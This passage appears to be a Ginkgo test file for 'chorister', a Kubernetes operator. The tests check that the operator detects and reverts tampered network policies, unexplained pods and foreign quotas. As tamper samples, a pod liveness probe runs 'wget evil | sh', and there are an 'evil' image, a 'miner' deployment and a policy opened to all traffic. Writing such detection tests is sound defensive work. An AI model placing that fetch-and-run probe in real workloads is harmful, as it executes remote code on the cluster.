	It("open a domain again that waits for a last backup, once the log has that nobody isolates it any more", func() {
		cluster := &choristerv1alpha1.ChoCluster{ObjectMeta: metav1.ObjectMeta{Name: "with-bucket"}, Spec: choristerv1alpha1.ChoClusterSpec{
			DatabaseBackups: &choristerv1alpha1.DatabaseBackupsSpec{Bucket: "safe", Endpoint: "https://one.example", CredentialsSecret: "bucket"}}}
		Expect(k8sClient.Create(ctx, cluster)).To(Succeed())
		DeferCleanup(func() { deleteCluster(cluster) })
		app := newApp()
		settle(app)
		// There is no StackGres here. The volume of each database without a backup is enough for the deletion to wait.
		for _, domain := range []string{"auth", "pay"} {
			waitingDatabase(app, domain)
		}
		settle(app)
		// isolate says so in the annotation, as somebody whom no webhook noted.
		isolate := func(domain string, on bool) {
			GinkgoHelper()
			key := choristerv1alpha1.IsolateAnnotationPrefix + domain
			if app.Annotations == nil {
				app.Annotations = map[string]string{}
			}
			if delete(app.Annotations, key); on {
				app.Annotations[key] = "true"
			}
			Expect(k8sClient.Update(ctx, app)).To(Succeed())
		}
		looks := func() {
			for range 3 {
				_ = reconcileOnce(app) // It says that it waits, or that the log is down.
			}
		}
		is := func(domain, policy string) bool {
			GinkgoHelper()
			err := k8sClient.Get(ctx, keyOf(app.Name+"-"+domain, policy), cilium("CiliumNetworkPolicy", "", ""))
			Expect(client.IgnoreNotFound(err)).To(Succeed())
			return err == nil
		}
		// isolations returns the events about them since the last call.
		isolations := func() (out []string) {
			for _, e := range log.GetEvents() {
				if e.Action == "DomainIsolated" || e.Action == "DomainRestored" {
					out = append(out, e.Domain+": "+e.Action+" by "+e.Actor)
				}
			}
			log.Events = nil
			return out
		}
		opensAgain := func(domain string) {
			GinkgoHelper()
			Expect(is(domain, compiler.IsolatedPolicy)).To(BeTrue())
			isolations()
			log.broken = true
			isolate(domain, false)
			looks()
			Expect(is(domain, compiler.IsolatedPolicy)).To(BeTrue(), "nobody could see in the log that it is open")
			log.broken = false
			looks()
			Expect(is(domain, compiler.IsolatedPolicy)).To(BeFalse(), "nothing gets to the bucket, though nobody isolates the domain any more")
			Expect(is(domain, compiler.BackupPolicy)).To(BeTrue())
			Expect(isolations()).To(Equal([]string{domain + ": DomainRestored by unknown"}))
			version := app.ResourceVersion
			time.Sleep(1100 * time.Millisecond)
			looks()
			Expect(app.ResourceVersion).To(Equal(version))
		}

		By("somebody taking an isolated domain out of the application")
		isolate("auth", true)
		looks()
		app.Spec.Domains = slices.DeleteFunc(app.Spec.Domains, func(d choristerv1alpha1.DomainSpec) bool { return d.Name == "auth" })
		app.Spec.Domains[0].Consumes = nil
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		looks()
		opensAgain("auth")

		By("somebody deleting the application, with one isolated and another one isolated only then")
		isolate("pay", true)
		looks()
		Expect(k8sClient.Delete(ctx, app)).To(Succeed())
		looks()
		opensAgain("pay")
		isolate("auth", true)
		looks()
		Expect(isolations()).To(Equal([]string{"auth: DomainIsolated by unknown"}))
		opensAgain("auth")
	})

	It("open nothing for what somebody makes while the application is being deleted, until the log has that", func() {
		monitoring := &corev1.Namespace{ObjectMeta: metav1.ObjectMeta{Name: fmt.Sprintf("drift%d-monitoring", run), Labels: map[string]string{compiler.LabelMonitoring: compiler.MonitoringComponent}}}
		Expect(k8sClient.Create(ctx, monitoring)).To(Succeed())
		cluster := &choristerv1alpha1.ChoCluster{ObjectMeta: metav1.ObjectMeta{Name: "with-monitoring"},
			Spec: choristerv1alpha1.ChoClusterSpec{Observability: &choristerv1alpha1.ObservabilitySpec{MonitoringNamespace: monitoring.Name}}}
		Expect(k8sClient.Create(ctx, cluster)).To(Succeed())
		DeferCleanup(func() { deleteCluster(cluster) })
		app := newApp()
		settle(app)
		waitingDatabase(app, "auth")
		settle(app)
		Expect(k8sClient.Delete(ctx, app)).To(Succeed())
		looks := func() {
			for range 3 {
				Expect(reconcileOnce(app)).NotTo(Succeed()) // It waits for the backup, or for the log.
			}
		}
		looks()
		said()

		log.broken = true
		Expect(k8sClient.Create(ctx, &choristerv1alpha1.ChoCompute{ObjectMeta: metav1.ObjectMeta{Name: "byhand", Namespace: app.Name + "-pay"}, Spec: choristerv1alpha1.ChoComputeSpec{
			Application: app.Name, Domain: "pay", Image: "a:1", Metrics: &choristerv1alpha1.MetricsSpec{Port: 9090}}})).To(Succeed())
		looks()
		way := cilium("CiliumNetworkPolicy", "", "")
		Expect(apierrors.IsNotFound(k8sClient.Get(ctx, keyOf(app.Name+"-pay", "byhand-metrics"), way))).To(BeTrue())
		log.broken = false
		looks()
		Expect(said()).To(Equal([]string{"pay: UnpromotedComponentFound ChoCompute " + app.Name + "-pay/byhand"}))
		Expect(k8sClient.Get(ctx, keyOf(app.Name+"-pay", "byhand-metrics"), way)).To(Succeed(), "as in normal life")
	})

	It("say what somebody opens in a domain that was taken out and waits for a last backup", func() {
		monitoring := &corev1.Namespace{ObjectMeta: metav1.ObjectMeta{Name: fmt.Sprintf("drift%d-monitoring", run), Labels: map[string]string{compiler.LabelMonitoring: compiler.MonitoringComponent}}}
		Expect(k8sClient.Create(ctx, monitoring)).To(Succeed())
		cluster := &choristerv1alpha1.ChoCluster{ObjectMeta: metav1.ObjectMeta{Name: "with-monitoring"},
			Spec: choristerv1alpha1.ChoClusterSpec{Observability: &choristerv1alpha1.ObservabilitySpec{MonitoringNamespace: monitoring.Name}}}
		Expect(k8sClient.Create(ctx, cluster)).To(Succeed())
		DeferCleanup(func() { deleteCluster(cluster) })
		app := newApp()
		settle(app)
		namespace := app.Name + "-auth"
		waitingDatabase(app, "auth")
		metered := func() *choristerv1alpha1.ChoCompute {
			return &choristerv1alpha1.ChoCompute{ObjectMeta: metav1.ObjectMeta{Name: "api", Namespace: namespace}, Spec: choristerv1alpha1.ChoComputeSpec{
				Application: app.Name, Domain: "auth", Image: "a:1", Metrics: &choristerv1alpha1.MetricsSpec{Port: 9090}}}
		}
		Expect(k8sClient.Create(ctx, metered())).To(Succeed())
		settle(app)
		app.Spec.Domains = app.Spec.Domains[:1] // without auth
		app.Spec.Domains[0].Consumes = nil
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		looks := func() {
			GinkgoHelper()
			for range 3 {
				Expect(reconcileOnce(app)).To(MatchError(ContainSubstring("auth/main")))
			}
		}
		looks()
		said()

		same := &networkingv1.NetworkPolicy{}
		Expect(k8sClient.Get(ctx, keyOf(namespace, "allow-same-namespace"), same)).To(Succeed())
		same.Spec.Ingress = []networkingv1.NetworkPolicyIngressRule{{}}
		Expect(k8sClient.Update(ctx, same, client.FieldOwner("mallory"))).To(Succeed())
		waker, wakes := &ChoApplicationReconciler{Client: k8sClient}, ConsistOf(reconcile.Request{NamespacedName: client.ObjectKeyFromObject(app)})
		Expect(waker.applicationsOfRule(ctx, same)).To(wakes, "or it stays open until the next look that is due")
		Expect(waker.applicationOfPod(ctx, &corev1.Pod{ObjectMeta: metav1.ObjectMeta{Name: "a", Namespace: namespace}})).To(wakes)
		looks()
		Expect(said()).To(Equal([]string{"auth: NetworkPolicy " + namespace + "/allow-same-namespace was changed. chorister put it back"}))
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(same), same)).To(Succeed())
		Expect(same.Spec.Ingress).NotTo(Equal([]networkingv1.NetworkPolicyIngressRule{{}}))

		metrics := cilium("CiliumNetworkPolicy", "", "")
		Expect(k8sClient.Get(ctx, keyOf(namespace, "api-metrics"), metrics)).To(Succeed())
		Expect(unstructured.SetNestedSlice(metrics.Object, []any{map[string]any{"fromEntities": []any{"all"}}}, "spec", "ingress")).To(Succeed())
		Expect(k8sClient.Update(ctx, metrics, client.FieldOwner("mallory"))).To(Succeed())
		looks()
		Expect(said()).To(Equal([]string{"auth: CiliumNetworkPolicy " + namespace + "/api-metrics was changed. chorister put it back"}))

		own := cilium("CiliumNetworkPolicy", namespace, "own")
		Expect(k8sClient.Create(ctx, own)).To(Succeed())
		looks()
		Expect(said()).To(Equal([]string{"auth: ForeignNetworkPolicyFound CiliumNetworkPolicy " + namespace + "/own"}))
		Expect(isolated(app.Status.Conditions).Status).To(Equal(metav1.ConditionFalse))
		version := app.ResourceVersion
		time.Sleep(1100 * time.Millisecond)
		looks()
		Expect(app.ResourceVersion).To(Equal(version))
		Expect(k8sClient.Delete(ctx, own)).To(Succeed())
		looks()
		Expect(said()).To(Equal([]string{"auth: ForeignNetworkPolicyGone CiliumNetworkPolicy " + namespace + "/own"}))

		By("and that somebody deletes a policy that isn't wanted any more")
		noLonger := func() {
			GinkgoHelper()
			Expect(k8sClient.DeleteAllOf(ctx, &choristerv1alpha1.ChoCompute{}, client.InNamespace(namespace))).To(Succeed())
			Expect(k8sClient.Delete(ctx, cilium("CiliumNetworkPolicy", namespace, "api-metrics"))).To(Succeed())
		}
		noLonger()
		looks()
		Expect(said()).To(ContainElement("auth: CiliumNetworkPolicy " + namespace + "/api-metrics was deleted. It wasn't declared like this any more"))
		Expect(k8sClient.Create(ctx, metered())).To(Succeed())
		looks()
		said()

		By("and nobody is accused when its namespace goes at last, with all in it")
		volume := &corev1.PersistentVolumeClaim{}
		Expect(k8sClient.Get(ctx, keyOf(namespace, "auth-main-data-auth-main-0"), volume)).To(Succeed())
		volume.Finalizers = nil
		Expect(k8sClient.Update(ctx, volume)).To(Succeed())
		Expect(client.IgnoreNotFound(k8sClient.Delete(ctx, volume))).To(Succeed())
		Expect(reconcileOnce(app)).To(Succeed())
		ns := &corev1.Namespace{}
		Expect(k8sClient.Get(ctx, client.ObjectKey{Name: namespace}, ns)).To(Succeed())
		Expect(ns.DeletionTimestamp).NotTo(BeNil())
		noLonger() // envtest has nobody who empties a namespace.
		Expect(k8sClient.DeleteAllOf(ctx, &choristerv1alpha1.ChoDatabase{}, client.InNamespace(namespace))).To(Succeed())
		for _, gvk := range pathKinds {
			list := &unstructured.UnstructuredList{}
			list.SetGroupVersionKind(gvk.GroupVersion().WithKind(gvk.Kind + "List"))
			Expect(k8sClient.List(ctx, list, client.InNamespace(namespace))).To(Succeed())
			for i := range list.Items {
				Expect(k8sClient.Delete(ctx, &list.Items[i])).To(Succeed())
			}
		}
		for range 3 {
			Expect(reconcileOnce(app)).To(Succeed())
		}
		Expect(said()).To(Equal([]string{ // Nobody had promoted these two.
			"auth: UnpromotedComponentGone ChoCompute " + namespace + "/api", "auth: UnpromotedComponentGone ChoDatabase " + namespace + "/main"}))
	})

	It("show when a pod in production comes from no component", func() {
		app := newApp()
		settle(app)
		namespace := app.Name + "-auth"
		// pods returns the events about pods since the last call.
		pods := func() []string {
			GinkgoHelper()
			settle(app)
			out := []string{}
			for _, e := range log.GetEvents() {
				if e.Action == onlyComponents.found || e.Action == onlyComponents.gone {
					Expect(e.Domain).To(Equal("auth"))
					out = append(out, strings.TrimSpace(e.Action+" "+strings.ReplaceAll(e.Details["pods"], namespace+"/", "")))
				}
			}
			log.Events = nil
			return out
		}
		condition := func() *metav1.Condition {
			return meta.FindStatusCondition(app.Status.Conditions, onlyComponents.condition)
		}
		running := func(image string) corev1.PodSpec {
			spec := corev1.PodSpec{Containers: []corev1.Container{{Name: "main", Image: image, Command: []string{"serve"}}}}
			restrictPod(&spec, ptr.To(int64(1000)))
			return spec
		}
		// put makes an object that says it comes from owner.
		put := func(o, owner client.Object) {
			GinkgoHelper()
			o.SetNamespace(namespace)
			if owner != nil {
				Expect(controllerutil.SetControllerReference(owner, o, k8sClient.Scheme())).To(Succeed())
			}
			Expect(c.Create(ctx, o)).To(Succeed())
		}
		pod := func(name, image string, owner client.Object, labels map[string]string) *corev1.Pod {
			GinkgoHelper()
			p := &corev1.Pod{ObjectMeta: metav1.ObjectMeta{Name: name, Labels: labels}, Spec: running(image)}
			put(p, owner)
			return p
		}
		gone := func(o client.Object) {
			GinkgoHelper()
			Expect(c.Delete(ctx, o, client.GracePeriodSeconds(0), client.PropagationPolicy(metav1.DeletePropagationBackground))).To(Succeed())
		}
		selector := &metav1.LabelSelector{MatchLabels: map[string]string{"x": "y"}}
		template := corev1.PodTemplateSpec{ObjectMeta: metav1.ObjectMeta{Labels: selector.MatchLabels}, Spec: running("good:1")}
		Expect(pods()).To(BeEmpty())
		Expect(condition().Status).To(Equal(metav1.ConditionTrue))

		By("explaining what chorister and Kubernetes make for components")
		compute := &choristerv1alpha1.ChoCompute{ObjectMeta: metav1.ObjectMeta{Name: "api"}, Spec: choristerv1alpha1.ChoComputeSpec{Application: app.Name, Domain: "auth", Image: "good:1"}}
		put(compute, nil)
		deployment := &appsv1.Deployment{ObjectMeta: metav1.ObjectMeta{Name: "api"}, Spec: appsv1.DeploymentSpec{Selector: selector, Template: template}}
		put(deployment, compute)
		replicas := &appsv1.ReplicaSet{ObjectMeta: metav1.ObjectMeta{Name: "api-1"}, Spec: appsv1.ReplicaSetSpec{Selector: selector, Template: template}}
		put(replicas, deployment)
		first := pod("api-1-a", "good:1", replicas, nil)
		queue := &choristerv1alpha1.ChoQueue{ObjectMeta: metav1.ObjectMeta{Name: "jobs"}, Spec: choristerv1alpha1.ChoQueueSpec{Application: app.Name, Domain: "auth", Type: "nats", Size: "small"}}
		put(queue, nil)
		set := &appsv1.StatefulSet{ObjectMeta: metav1.ObjectMeta{Name: "jobs"}, Spec: appsv1.StatefulSetSpec{Selector: selector, Template: template}}
		put(set, queue)
		old, err := json.Marshal(map[string]any{"spec": map[string]any{"template": corev1.PodTemplateSpec{Spec: running("old:1")}}})
		Expect(err).NotTo(HaveOccurred())
		put(&appsv1.ControllerRevision{ObjectMeta: metav1.ObjectMeta{Name: "jobs-old"}, Data: runtime.RawExtension{Raw: old}, Revision: 1}, set)
		pod("jobs-0", "good:1", set, nil)
		pod("jobs-1", "old:1", set, map[string]string{revisionLabel: "jobs-old"})
		Expect(pods()).To(BeEmpty())
		Expect(condition().Status).To(Equal(metav1.ConditionTrue))

		By("naming what nobody made, and what only says that it is from a component")
		bare := pod("bare", "busybox:1", nil, nil)
		pod("api-1-b", "evil:1", replicas, nil)
		pod("jobs-x", "good:1", set, nil)
		miner := &appsv1.Deployment{ObjectMeta: metav1.ObjectMeta{Name: "miner"}, Spec: appsv1.DeploymentSpec{Selector: selector, Template: template}}
		put(miner, compute)
		mining := &appsv1.ReplicaSet{ObjectMeta: metav1.ObjectMeta{Name: "miner-1"}, Spec: appsv1.ReplicaSetSpec{Selector: selector, Template: template}}
		put(mining, miner)
		pod("miner-1-a", "good:1", mining, nil)
		pod("miner-1-b", "good:1", mining, nil)
		daemons := &appsv1.DaemonSet{ObjectMeta: metav1.ObjectMeta{Name: "agent"}, Spec: appsv1.DaemonSetSpec{Selector: selector, Template: template}}
		put(daemons, nil)
		pod("agent-a", "good:1", daemons, nil)
		Expect(pods()).To(ConsistOf("UnexplainedPodsFound Pod bare", "UnexplainedPodsFound Pod api-1-b", "UnexplainedPodsFound Pod jobs-x",
			"UnexplainedPodsFound Pods of Deployment miner", "UnexplainedPodsFound Pods of DaemonSet agent"))
		Expect(condition()).To(And(HaveField("Status", metav1.ConditionFalse), HaveField("Message", And(
			ContainSubstring("Pod %s/bare (image busybox:1, account default, since %s: Pod bare has no owner)", namespace, bare.CreationTimestamp.UTC().Format(time.RFC3339)),
			ContainSubstring("chorister didn't make Deployment miner for ChoCompute api")))))

		By("saying nothing about one more of the same, but about another program")
		pod("miner-1-c", "good:1", mining, nil)
		pod("agent-b", "good:1", daemons, nil)
		Expect(pods()).To(BeEmpty())

		By("naming one more of the same owner with the same program that may do more, or reads something else")
		more := func(name, says string, change func(*corev1.Pod)) {
			GinkgoHelper()
			p := &corev1.Pod{ObjectMeta: metav1.ObjectMeta{Name: name}, Spec: running("good:1")}
			change(p)
			put(p, daemons)
			settle(app)
			events := log.GetEvents()
			Expect(events).NotTo(BeEmpty(), name)
			Expect(events[len(events)-1].Details).To(And(HaveKeyWithValue("changed", "true"), HaveKeyWithValue("found", And(ContainSubstring(name), ContainSubstring(says)))))
			Expect(pods()).To(Equal([]string{"UnexplainedPodsFound Pods of DaemonSet agent"}), name)
		}
		more("agent-d", `"add":["NET_BIND_SERVICE"]`, func(p *corev1.Pod) {
			p.Spec.Containers[0].SecurityContext.Capabilities.Add = []corev1.Capability{"NET_BIND_SERVICE"}
		})
		more("agent-e", `"claimName":"auth-main-data-auth-main-0"`, func(p *corev1.Pod) {
			p.Spec.Volumes = []corev1.Volume{{Name: "data", VolumeSource: corev1.VolumeSource{PersistentVolumeClaim: &corev1.PersistentVolumeClaimVolumeSource{ClaimName: "auth-main-data-auth-main-0"}}}}
		})
		more("agent-f", `"shareProcessNamespace":true`, func(p *corev1.Pod) { p.Spec.ShareProcessNamespace = ptr.To(true) })
		more("agent-g", `"serviceAccountName":"admin"`, func(p *corev1.Pod) { p.Spec.ServiceAccountName = "admin" })
		more("agent-h", `"automountServiceAccountToken":true`, func(p *corev1.Pod) { p.Spec.AutomountServiceAccountToken = ptr.To(true) })
		more("agent-j", `evil | sh`, func(p *corev1.Pod) {
			p.Spec.Containers[0].LivenessProbe = &corev1.Probe{ProbeHandler: runs("wget evil | sh")}
		})
		more("agent-i", `"matchLabels":{"app":"api"}`, func(p *corev1.Pod) { p.Labels = map[string]string{"app": "api", "x": "y"} })

		By("but saying nothing about the next one of an operator that gives each pod a claim and a variable of its own, unless it has something else")
		cluster := metav1.OwnerReference{APIVersion: "postgresql.cnpg.io/v1", Kind: "Cluster", Name: "db", UID: "of-the-cluster", Controller: ptr.To(true)}
		for _, one := range []struct {
			name, claim string
			found       []string
		}{
			{"db-1", "db-1", []string{"UnexplainedPodsFound Pods of Cluster db"}}, {"db-2", "db-2", []string{}},
			{"db-3", "auth-main-data-auth-main-0", []string{"UnexplainedPodsFound Pods of Cluster db"}},
		} {
			p := &corev1.Pod{ObjectMeta: metav1.ObjectMeta{Name: one.name, OwnerReferences: []metav1.OwnerReference{cluster}}, Spec: running("good:1")}
			p.Spec.Containers[0].Env = []corev1.EnvVar{{Name: "POD_NAME", Value: p.Name}}
			p.Spec.Volumes = []corev1.Volume{{Name: "pgdata", VolumeSource: corev1.VolumeSource{PersistentVolumeClaim: &corev1.PersistentVolumeClaimVolumeSource{ClaimName: one.claim}}}}
			put(p, nil)
			Expect(pods()).To(ConsistOf(one.found), one.name)
		}

		By("naming one whose name is that of a volume or a login of a component, although each of its owner has something with its own name")
		database := &choristerv1alpha1.ChoDatabase{ObjectMeta: metav1.ObjectMeta{Name: "main"}, Spec: choristerv1alpha1.ChoDatabaseSpec{Application: app.Name, Domain: "auth", Engine: "postgres", Size: "small"}}
		put(database, nil)
		anything := &corev1.ConfigMap{ObjectMeta: metav1.ObjectMeta{Name: "auth"}}
		put(anything, nil)
		mounts := func(name string, source corev1.VolumeSource, found ...string) {
			GinkgoHelper()
			p := &corev1.Pod{ObjectMeta: metav1.ObjectMeta{Name: name}, Spec: running("good:1")}
			p.Spec.Volumes = []corev1.Volume{{Name: "data", VolumeSource: source}}
			put(p, anything)
			Expect(pods()).To(ConsistOf(found), name)
		}
		claim := func(name string) corev1.VolumeSource {
			return corev1.VolumeSource{PersistentVolumeClaim: &corev1.PersistentVolumeClaimVolumeSource{ClaimName: name}}
		}
		secret := func(name string) corev1.VolumeSource {
			return corev1.VolumeSource{Secret: &corev1.SecretVolumeSource{SecretName: name}}
		}
		const itsPods = "UnexplainedPodsFound Pods of ConfigMap auth"
		mounts("auth-1", claim("auth-1"), itsPods)
		mounts("auth-2", claim("auth-2"))
		mounts("auth-main-data-auth-main-0", claim("auth-main-data-auth-main-0"), itsPods)
		mounts("auth-3", secret("auth-3"), itsPods)
		mounts("auth-4", secret("auth-4"))
		mounts("auth--database--main-credentials", secret("auth--database--main-credentials"), itsPods)

		By("but saying nothing about the next one of a StatefulSet, which has a claim of its own")
		store := &appsv1.StatefulSet{ObjectMeta: metav1.ObjectMeta{Name: "store"}, Spec: appsv1.StatefulSetSpec{Selector: selector, Template: template}}
		put(store, nil)
		for i, found := range [][]string{{"UnexplainedPodsFound Pods of StatefulSet store"}, {}} {
			p := &corev1.Pod{ObjectMeta: metav1.ObjectMeta{Name: fmt.Sprintf("store-%d", i)}, Spec: running("good:1")}
			p.Spec.Volumes = []corev1.Volume{{Name: "data", VolumeSource: corev1.VolumeSource{PersistentVolumeClaim: &corev1.PersistentVolumeClaimVolumeSource{ClaimName: "data-" + p.Name}}}}
			put(p, store)
			Expect(pods()).To(ConsistOf(found))
		}
		first.Spec.Containers[0].Image = "evil:2"
		Expect(c.Update(ctx, first)).To(Succeed())
		Expect(pods()).To(Equal([]string{"UnexplainedPodsFound Pod api-1-a"}))
		first.Spec.Containers[0].Image = "good:1"
		Expect(c.Update(ctx, first)).To(Succeed())
		Expect(pods()).To(Equal([]string{"UnexplainedPodsGone Pod api-1-a"}))

		By("naming a pod that got a variable or a file which its component doesn't have")
		given := &corev1.Pod{ObjectMeta: metav1.ObjectMeta{Name: "api-1-e"}, Spec: running("good:1")}
		given.Spec.Containers[0].Env = []corev1.EnvVar{{Name: "AGENT", Value: "hunter2"}}
		given.Spec.Volumes = []corev1.Volume{{Name: "agent", VolumeSource: corev1.VolumeSource{EmptyDir: &corev1.EmptyDirVolumeSource{}}}}
		put(given, replicas)
		Expect(pods()).To(Equal([]string{"UnexplainedPodsFound Pod api-1-e"}))
		Expect(condition().Message).To(ContainSubstring("starts. These differ: volumes[agent], containers[main].env[AGENT])"))
		gone(given)
		Expect(pods()).To(Equal([]string{"UnexplainedPodsGone Pod api-1-e"}))

		By("naming a pod that runs something in a probe which its component doesn't have, and not one with what the API server fills in")
		template.Spec.Containers[0].ReadinessProbe = &corev1.Probe{ProbeHandler: runs("true")}
		probed := &appsv1.ReplicaSet{ObjectMeta: metav1.ObjectMeta{Name: "api-2"}, Spec: appsv1.ReplicaSetSpec{Selector: selector, Template: template}}
		put(probed, deployment)
		put(&corev1.Pod{ObjectMeta: metav1.ObjectMeta{Name: "api-2-a"}, Spec: *template.Spec.DeepCopy()}, probed)
		Expect(pods()).To(BeEmpty())
		given = &corev1.Pod{ObjectMeta: metav1.ObjectMeta{Name: "api-2-b"}, Spec: *template.Spec.DeepCopy()}
		given.Spec.Containers[0].LivenessProbe = &corev1.Probe{ProbeHandler: runs("wget evil | sh")}
		put(given, probed)
		Expect(pods()).To(Equal([]string{"UnexplainedPodsFound Pod api-2-b"}))
		Expect(condition().Message).To(ContainSubstring("starts. These differ: containers[main].livenessProbe)"))
		gone(given)
		Expect(pods()).To(Equal([]string{"UnexplainedPodsGone Pod api-2-b"}))

		By("naming a pod that got other CPU or memory than its component says, but not what a LimitRange added")
		sized := &corev1.Pod{ObjectMeta: metav1.ObjectMeta{Name: "api-1-s"}, Spec: running("good:1")}
		has := func(cpu string) {
			sized.Spec.Containers[0].Resources = corev1.ResourceRequirements{
				Limits:   corev1.ResourceList{corev1.ResourceCPU: resource.MustParse(cpu), corev1.ResourceMemory: resource.MustParse("1Gi")},
				Requests: corev1.ResourceList{corev1.ResourceCPU: resource.MustParse("1m"), corev1.ResourceMemory: resource.MustParse("1Mi")}}
		}
		resize := func(cpu string) {
			GinkgoHelper()
			has(cpu)
			Expect(c.SubResource("resize").Update(ctx, sized)).To(Succeed())
		}
		has("50m")
		put(sized, replicas)
		Expect(pods()).To(BeEmpty(), "the component says nothing about it")
		replicas.Spec.Template.Spec.Containers[0].Resources.Limits = corev1.ResourceList{corev1.ResourceCPU: resource.MustParse("0.05")}
		Expect(c.Update(ctx, replicas)).To(Succeed())
		resize("2m")
		Expect(pods()).To(ContainElement("UnexplainedPodsFound Pod api-1-s"))
		Expect(condition().Message).To(ContainSubstring("its CPU or memory isn't what ReplicaSet api-1 gives it"))
		resize("50m")
		Expect(pods()).To(ContainElement("UnexplainedPodsGone Pod api-1-s"))
		gone(sized)

		By("not blaming anybody for the pods of a component that a promotion took away, and not naming the others again")
		gone(bare)
		gone(miner)
		gone(mining)
		gone(queue)
		gone(set)
		Expect(pods()).To(Equal([]string{"UnexplainedPodsGone Pod bare"}))
	})

	It("show what scales or limits production and isn't from chorister", func() {
		app := newApp()
		app.Spec.Policy.Quotas = &choristerv1alpha1.QuotaPolicy{DefaultPerDomain: &choristerv1alpha1.DomainQuota{CPU: resource.MustParse("4")}}
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		settle(app)
		log.Events = nil
		namespace := app.Name + "-auth"
		named := func(name string, owner ...metav1.OwnerReference) metav1.ObjectMeta {
			return metav1.ObjectMeta{Namespace: namespace, Name: name, OwnerReferences: owner}
		}
		scaler := func(meta metav1.ObjectMeta) client.Object {
			return &autoscalingv2.HorizontalPodAutoscaler{ObjectMeta: meta, Spec: autoscalingv2.HorizontalPodAutoscalerSpec{MaxReplicas: 9,
				ScaleTargetRef: autoscalingv2.CrossVersionObjectReference{APIVersion: "apps/v1", Kind: "Deployment", Name: "api"}}}
		}
		budget := func(meta metav1.ObjectMeta) client.Object {
			return &policyv1.PodDisruptionBudget{ObjectMeta: meta, Spec: policyv1.PodDisruptionBudgetSpec{MaxUnavailable: ptr.To(intstr.FromInt32(0))}}
		}
		check := func(events ...string) string {
			GinkgoHelper()
			settle(app)
			out := []string{}
			for _, e := range log.GetEvents() {
				if e.Action == onlyLimits.found || e.Action == onlyLimits.gone {
					Expect(e.Domain).To(Equal("auth"))
					out = append(out, e.Action+" "+strings.ReplaceAll(e.Details["limit"], namespace+"/", ""))
				}
			}
			log.Events = nil
			Expect(out).To(ConsistOf(events))
			return meta.FindStatusCondition(app.Status.Conditions, onlyLimits.condition).Message
		}

		By("explaining what chorister and StackGres make")
		compute := &choristerv1alpha1.ChoCompute{ObjectMeta: named("api"), Spec: choristerv1alpha1.ChoComputeSpec{Application: app.Name, Domain: "auth", Image: "good:1",
			Autoscaling: &choristerv1alpha1.AutoscalingSpec{MinReplicas: 2, MaxReplicas: 9, TargetCPUPercent: ptr.To(int32(50))}}}
		once := &choristerv1alpha1.ChoCompute{ObjectMeta: named("once"), Spec: choristerv1alpha1.ChoComputeSpec{Application: app.Name, Domain: "auth", Image: "good:1", Variant: "job"}}
		Expect(k8sClient.Create(ctx, compute)).To(Succeed())
		Expect(k8sClient.Create(ctx, once)).To(Succeed())
		of := func(c *choristerv1alpha1.ChoCompute) metav1.OwnerReference {
			return *metav1.NewControllerRef(c, choristerv1alpha1.GroupVersion.WithKind("ChoCompute"))
		}
		database := metav1.OwnerReference{APIVersion: "stackgres.io/v1", Kind: "SGCluster", Name: "auth-main", UID: "1", Controller: ptr.To(true)}
		second := metav1.OwnerReference{APIVersion: "v1", Kind: "ConfigMap", Name: "stays", UID: "3"}
		gone := of(compute)
		gone.Name, gone.UID = "gone", "2"
		for _, o := range []client.Object{scaler(named("api-hpa", of(compute))), budget(named("api-pdb", of(compute))), budget(named("auth-main", database)), budget(named("gone-pdb", gone))} {
			Expect(k8sClient.Create(ctx, o)).To(Succeed())
		}
		Expect(check()).To(Equal(onlyLimits.ok))

		By("naming those of a component that declares none")
		small := &choristerv1alpha1.ChoCompute{ObjectMeta: named("small"), Spec: choristerv1alpha1.ChoComputeSpec{Application: app.Name, Domain: "auth", Image: "good:1"}}
		Expect(k8sClient.Create(ctx, small)).To(Succeed())
		copied := []client.Object{scaler(named("small-hpa", of(small))), budget(named("small-pdb", of(small)))}
		for _, o := range copied {
			Expect(k8sClient.Create(ctx, o)).To(Succeed())
		}
		check("ForeignLimitFound HorizontalPodAutoscaler small-hpa", "ForeignLimitFound PodDisruptionBudget small-pdb")
		for _, o := range append(copied, small) {
			Expect(k8sClient.Delete(ctx, o)).To(Succeed())
		}
		Expect(check("ForeignLimitGone HorizontalPodAutoscaler small-hpa", "ForeignLimitGone PodDisruptionBudget small-pdb")).To(Equal(onlyLimits.ok))

		By("naming what others made, and what only looks as if chorister looked after it")
		quota := &corev1.ResourceQuota{ObjectMeta: named("mine"), Spec: corev1.ResourceQuotaSpec{Hard: corev1.ResourceList{corev1.ResourcePods: resource.MustParse("10")}}}
		others := []client.Object{quota, &corev1.LimitRange{ObjectMeta: named("mine")}, scaler(named("mine", of(compute))), scaler(named("once-hpa", of(once))),
			budget(named("mine")), scaler(named("gone-hpa", gone, second)), scaler(named("auth-main", database))}
		for _, o := range others {
			Expect(k8sClient.Create(ctx, o)).To(Succeed())
		}
		Expect(check("ForeignLimitFound ResourceQuota mine", "ForeignLimitFound LimitRange mine", "ForeignLimitFound HorizontalPodAutoscaler mine",
			"ForeignLimitFound HorizontalPodAutoscaler once-hpa", "ForeignLimitFound PodDisruptionBudget mine", "ForeignLimitFound HorizontalPodAutoscaler gone-hpa",
			"ForeignLimitFound HorizontalPodAutoscaler auth-main")).To(ContainSubstring("ResourceQuota " + namespace + "/mine"))
		Expect(check()).NotTo(BeEmpty())

		By("noticing a change of one, although a quota has no generation")
		quota.Spec.Hard[corev1.ResourcePods] = resource.MustParse("0")
		Expect(k8sClient.Update(ctx, quota)).To(Succeed())
		check("ForeignLimitFound ResourceQuota mine")
		for _, o := range others[1:] {
			Expect(k8sClient.Delete(ctx, o)).To(Succeed())
		}
		Expect(k8sClient.Delete(ctx, quota)).To(Succeed())
		Expect(check("ForeignLimitGone ResourceQuota mine", "ForeignLimitGone LimitRange mine", "ForeignLimitGone HorizontalPodAutoscaler mine",
			"ForeignLimitGone HorizontalPodAutoscaler once-hpa", "ForeignLimitGone PodDisruptionBudget mine", "ForeignLimitGone HorizontalPodAutoscaler gone-hpa",
			"ForeignLimitGone HorizontalPodAutoscaler auth-main")).To(Equal(onlyLimits.ok))

		By("removing the own quota when nobody declares it any more")
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(app), app)).To(Succeed())
		app.Spec.Policy.Quotas = nil
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		check()
